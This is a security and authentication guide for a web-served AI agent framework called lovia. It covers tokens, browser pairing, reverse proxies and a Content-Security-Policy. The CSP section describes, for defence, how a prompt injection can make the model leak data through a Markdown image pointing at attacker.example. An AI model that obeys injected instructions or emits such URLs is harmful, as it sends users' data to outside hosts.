# Authentication and security

Who may reach a served app, and what to check before others use it. For
running it in production — workers, backups, reverse-proxy limits — see
[Deployment](deployment.md).

## Authentication

`serve()` is safe by default: an Agent served on a non-loopback host gets a
generated token, printed once together with a ready `/?token=...` UI link,
and an app built with neither `token` nor `auth` is refused there. The
business API is never exposed anonymously on a non-loopback address. On
loopback such an app answers paired browsers alone (below).

On loopback with no token, the API answers this machine's own address alone:
a request whose `Host` is not `localhost`, a loopback address or a
`*.localhost` name gets a 403 (`local_origin_required`). That is what stops a
web page whose domain was pointed at `127.0.0.1` (DNS rebinding) from
starting runs or reading files.

A reverse proxy that forwards the public `Host` (Caddy by default, nginx with
`proxy_set_header Host $host`) is told apart from such a page by naming what
it forwards under — a domain or an address, repeatable:

```python
serve(app, allowed_hosts=["chat.example.com"])   # or: lovia web --allowed-host chat.example.com
```

This is not authentication: anyone who reaches the proxy under that name gets
in, so the proxy signs people in. An app with a `token` or `auth` is not
checked at all. The check is `serve()`'s (and `lovia web`'s): an unguarded app
you run or mount yourself is not checked either, nor paired.

```python
serve(create_app(agent, token="s3cret"), host="0.0.0.0")   # fixed token
serve(agent, host="0.0.0.0")                                # generated + printed
```

The token guards every API route of lovia's. A route you add takes the same
check with `dependencies=[Depends(require_token("s3cret"))]`
(`from lovia.web import require_token`).
`/healthz`, `/api/docs`, `/api/openapi.json`, the UI shell, and static assets
remain public. The apps `lovia web` builds also answer the probe at `/health`
(an `--app` app is served as built). Clients can supply the token in two ways:

- **Plain API requests and chat SSE** send
  `Authorization: Bearer <token>`. Chat streams use `fetch`, so headers work.
- **The bundled UI** stores the token in a cookie. `/api/events` uses
  `EventSource`, which cannot set custom headers, so it authenticates with the
  cookie; `<img>` previews and download links use it too. The UI reads the
  token from a `/?token=...` link or asks for it after a 401.

For sessions, OAuth, or per-user identity, replace the built-in check with any
FastAPI dependency — it guards the same routes:

```python
async def my_auth(request: Request) -> None:
    if not valid(request):
        raise HTTPException(status_code=401)

serve(create_app(agent, auth=my_auth), host="0.0.0.0")
```

It guards exactly what the token would, which has four consequences:

- **The bundled UI needs a cookie.** `EventSource`, `<img>` previews, and
  download links cannot send custom headers, so a dependency that reads only
  `Authorization` locks them out. Accept your session cookie as well.
- **Routes you add are yours to guard.** Include them with
  `dependencies=[Depends(my_auth)]`. The UI shell and `/api/docs` stay
  public; to gate the whole site, use middleware or your reverse proxy.
- **It runs before the body is read**, so a refused request's body never is. A
  dependency that needs it (to check a signature) uses `await request.body()`,
  not `request.stream()` or a `Body()` parameter. On an
  [extension's](web-ui.md#extensions-beta) routes it runs twice: once ahead of the
  body, once as the routes' own dependency.
- **A front end on another origin** that authenticates with cookies needs
  credentialed CORS, which `cors_origins` does not enable (see below).

For that cross-origin case, leave `cors_origins` unset and add the middleware
yourself:

```python
from fastapi.middleware.cors import CORSMiddleware

app = create_app(agent, auth=my_auth)
app.add_middleware(
    CORSMiddleware,
    allow_origins=["https://chat.example.com"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)
```

If the two origins are different *sites* (not just subdomains of one), the
cookie must be `SameSite=None`, so defend against CSRF yourself: several
endpoints (cancel, run a schedule now, upload) are body-less or multipart
POSTs — "simple" requests that skip the CORS preflight. The token cookie is
`SameSite=Strict` and unaffected.

**Signing in.** The bundled page can't show your login form, so tell it where
the form lives. With `ui=ChatUI(login_url="/login?next={next}")`, an API call
your dependency answers with 401 sends the browser there, `{next}` replaced by
the URL-encoded path (and query) of the current page. Without `login_url` the
page only says the user is signed out. A burst of 401s acts once, and the
token check's own 401 (code `server_token`) keeps its token prompt.

**Signing out.** The page keeps its UI state in the browser — unsent drafts
and attachments, panel layout, preferences — under `localStorage` and
`sessionStorage` keys that all start with `lovia-`. On a shared browser, have
your own sign-out clear them before it leaves the page:

```js
for (const store of [localStorage, sessionStorage])
  for (const key of Object.keys(store)) if (key.startsWith('lovia-')) store.removeItem(key);
```

`create_app()` alone enables no authentication; under another ASGI server,
pass `token` or `auth` yourself. `serve()` only judges apps built by
`create_app()` — an app of your own, one that mounts a lovia app say, keeps
its own middleware and is run as is.

### lovia web on this machine

The Host check stops a foreign web page, not a program on this machine — and
the agent's own `shell` is one. So an app lovia serves on loopback with
neither `token` nor `auth` answers a **paired browser** alone: `lovia web`,
`lovia web --app module:agent` or `--app module:app`, and `serve(app)`.

- The first start opens this machine's browser on a one-time link,
  `http://127.0.0.1:5683/#pair=<code>`, good for a minute and one browser:
  the page hands the code to `POST /auth/pair`, gets two secrets, and the
  chat opens. From then on the plain address works, a bookmark too, across
  restarts; a pairing doesn't expire. Every later start opens nothing.
- It prints the link instead (good for five minutes) with `--no-open` or
  `LOVIA_WEB_NO_OPEN=1`, over SSH, on a Linux without a display, behind a
  `--root-path`, under `--reload`, or when no browser opens. Only to a
  terminal: started by a service, or with its output redirected to a log,
  it prints the address and a reminder to start it in a terminal.
- The page keeps one secret in `localStorage` and sends it with every
  request; everything but the next item needs it. The other is an
  `HttpOnly`, `SameSite=Strict` cookie, which reads only what a page can't
  add a header to: the event stream, and the files, attachments, images and
  logs it shows or downloads by URL — never chats, settings or secrets.
  Cookies don't tell ports apart, so a page on another port of this machine
  can make the browser send it, but `localStorage` belongs to this port
  alone.
- A browser that isn't paired sees only "This browser isn't paired yet";
  its other tabs follow once one of them pairs. Settings → General →
  **Pair another browser** gives a paired browser a fresh link for another
  one.
- The server keeps each browser's SHA-256 digests in a file per listener,
  `<home>/web-pairings-<host>-<port>.json` (`<home>`: the app's lovia home,
  `--home` say, else `~/.lovia`): reading it opens nothing, and no agent tool may open or write
  it, nor any browser's profile. To forget every browser, delete
  `<home>/web-pairings-*.json` and restart: the next start pairs anew. A
  file that can't be read pairs no browser.
- `POST /auth/pair` takes a code from this server's own page alone (its
  `Origin`). Other requests without a secret answer `401`
  (`pairing_required`).
- [Extensions'](web-ui.md#extensions-beta) `ctx.api` carries a token of its
  own, made at each start, kept in memory, never printed.

Scripts and tools that call the API set a token: start `lovia web` with
`LOVIA_WEB_TOKEN` and send it as `Authorization: Bearer <token>`. A token
turns pairing off (the browser then asks for the token), as do `auth=` and a
non-loopback `--host`, which keep the rules above. An app served by plain
uvicorn, or mounted into an app of your own, is not paired: give it a
`token` or `auth`, or any program on the machine can call it.

This closes the API to a program that only makes HTTP requests, and keeps
it from changing anything with a cookie it got a browser to send. It is not
isolation between programs of one OS user: one that can read your browser's
profile, or change lovia's files, has the browser's access. The agent's file
tools may not read the common browsers' profiles; for more, run the agent as
another user or in a VM.

Behind a reverse proxy (below), name the address people open with
`--allowed-host`: a browser pairs from that page, and its `Origin` names it.
The proxy forwards either nginx's default `Host` (the upstream's) or the
public one with its port (`proxy_set_header Host $http_host;`), and the
scheme (`proxy_set_header X-Forwarded-Proto $scheme;`), so the cookie is
`Secure` over HTTPS.

## Serving under a path prefix

Behind a reverse proxy that serves the app at `/lovia/` and strips the prefix
before forwarding, tell uvicorn the prefix:

```nginx
location /lovia/ {
    proxy_pass http://127.0.0.1:5683/;   # the trailing slash strips /lovia
    proxy_set_header X-Forwarded-Proto $scheme;
}
```

```python
serve(app, root_path="/lovia")           # or: lovia web --root-path /lovia
```

The page takes the prefix from each request, so its assets, API calls, event
stream, and token cookie all stay under it; two instances under one host keep
separate tokens. Asset URLs carry no scheme or host, so a proxy that
terminates TLS never turns them into blocked `http://` loads. The server
itself still answers at the root: open the page through the proxy.

To host a `create_app()` app inside an existing FastAPI app instead, mount it
([HTTP API](http-api.md#mounting-a-create_app-app)); the prefix works the same
way.

## Security checklist

- An unguarded app on loopback answers every program on the machine, the
  agent's shell included; `lovia web` and `serve()` pair browsers for that
  reason. Give an app you run otherwise a `token` or `auth` before its agent
  may run commands.
- Keep `host="127.0.0.1"` for personal use; non-loopback binds are
  token-guarded automatically, but the token then protects everything —
  treat it like a password.
- Restrict or disable writable Workspace access for untrusted users: anyone
  holding the token can make the agent edit files or run shell commands.
- Configure `suspend_after` so unanswered approvals suspend their runs instead of occupying capacity.
- Use one worker and back up the SQLite database.
- For real multi-user exposure add TLS, per-user auth (`auth=`), and rate
  limiting — a shared token is single-user security.
- An approval card is answered by whoever is chatting, so on a service for
  other people `ask` means `allow`: make access outside the workspace a
  `deny` and keep secrets off the file system the agent can reach (see
  [Workspace](workspace.md#modes)).
- The Files panel reads what the chat's mode reads without asking: in
  `coding` and `trusted` that includes files outside the root (the baseline's
  credential stores and `denied_paths` aside), so anyone with the page can
  open them there, as they could by asking the agent.
- lovia's home keeps three things from the agent's file tools in every mode,
  wherever `--home` puts it: `config.json` (the API keys), the record of
  which project MCP servers are on, and the extension trees
  (`extensions/`, `dev-extensions/`), whose code lovia runs as itself and
  whose data holds the extensions' tokens. They are neither read nor
  written; an `AGENTS.md` that links into one is not loaded, nor is a skill
  that leads into the extension trees.
- With [`create_app(settings_dir=)`](web-server.md#models-from-settings),
  that directory's `config.json` holds the API keys in plain text, and
  anyone who can use the page can change the models. Only a `settings_dir`
  inside an agent's local workspace is refused. The workspace baseline
  protects `~/.lovia/config.*` alone, so elsewhere the file is like any other
  outside the root: `coding` mode's file tools read it without asking, and a
  shell command can read any file the server's account can. Keep
  `settings_dir` away from what the agent works on and treat the file as a
  secret.
- The chat page sets no Content-Security-Policy, so your blocks and extension
  scripts may embed iframes from other sites. Untrusted content lovia renders
  (`html` pages, the Files panel's HTML preview) runs in frames that carry
  their own guard: an opaque origin that can't navigate itself away. A policy
  of your own (set at your proxy or in middleware) is inherited by those
  `srcdoc` frames, and the page relies on inline scripts, so its `script-src`
  must allow them; `frame-src` doesn't affect `srcdoc` frames. A starting
  policy is below.

See the complete [Deployment](deployment.md) guide before production use.

### A Content-Security-Policy

The page renders the model's Markdown, and an image there whose address
points at another host is fetched as soon as the reply shows. A model that
read something it shouldn't pass on (a prompt injection in a web page or a
file can ask it to) can put that data in the URL —
`![](https://attacker.example/?d=...)` — and the browser sends it. Links
still need a click; images don't.

The smallest policy that stops this limits where images load from. Put it in
the `head` block:

```html+jinja
{% block head %}
<meta http-equiv="Content-Security-Policy" content="img-src 'self' data: blob:">
{% endblock %}
```

`data:` is needed: the chart export and the stylesheet's icons use it.
lovia's own code shows no `blob:` image today; keeping `blob:` lets an
extension preview a file it holds. The `srcdoc` frames inherit the policy:
an `html` page already allows only `data:` and `blob:` images, but check the
Files panel's HTML preview if your users rely on it, since a previewed page's
images now pass this rule as well.

A stricter policy (a `default-src`, set in the same tag or as a header by
your proxy) must keep allowing what the page and its frames use:

```text
default-src 'self';
script-src 'self' 'unsafe-inline';
style-src 'self' 'unsafe-inline';
img-src 'self' data: blob:;
font-src 'self' data:;
media-src 'self' data: blob:;
connect-src 'self';
object-src 'self'
```

- `'unsafe-inline'` scripts: the theme script at the top of the page, the
  relay script in the frame around each untrusted document, and the `html`
  pages' own scripts. Styles: those frames' `<style>` elements.
- `connect-src 'self'`: the API calls and the `/api/events` stream.
- `object-src 'self'`: the PDF preview is an `<embed>`.
- `font-src data:` and `media-src data: blob:`: what an `html` page's own
  policy allows; leave them out and such a page loses them.
- Mermaid and ECharts load from the app's `/static/` on first use, so
  `'self'` covers them. No `'unsafe-eval'` is needed.
- Add the origins your `ChatUI(scripts=, styles=)` and blocks load from.
- `frame-src` doesn't affect the `srcdoc` frames; set it for your own
  iframes.

Check the browser console for CSP errors after adding one: an extension or
view of yours may need more than this list.

## See also

- [Deployment](deployment.md) — running the server in production
- [Web server](web-server.md) — `create_app()` options, `token` and `auth` among them
- [HTTP API](http-api.md#authentication) — the token on the wire
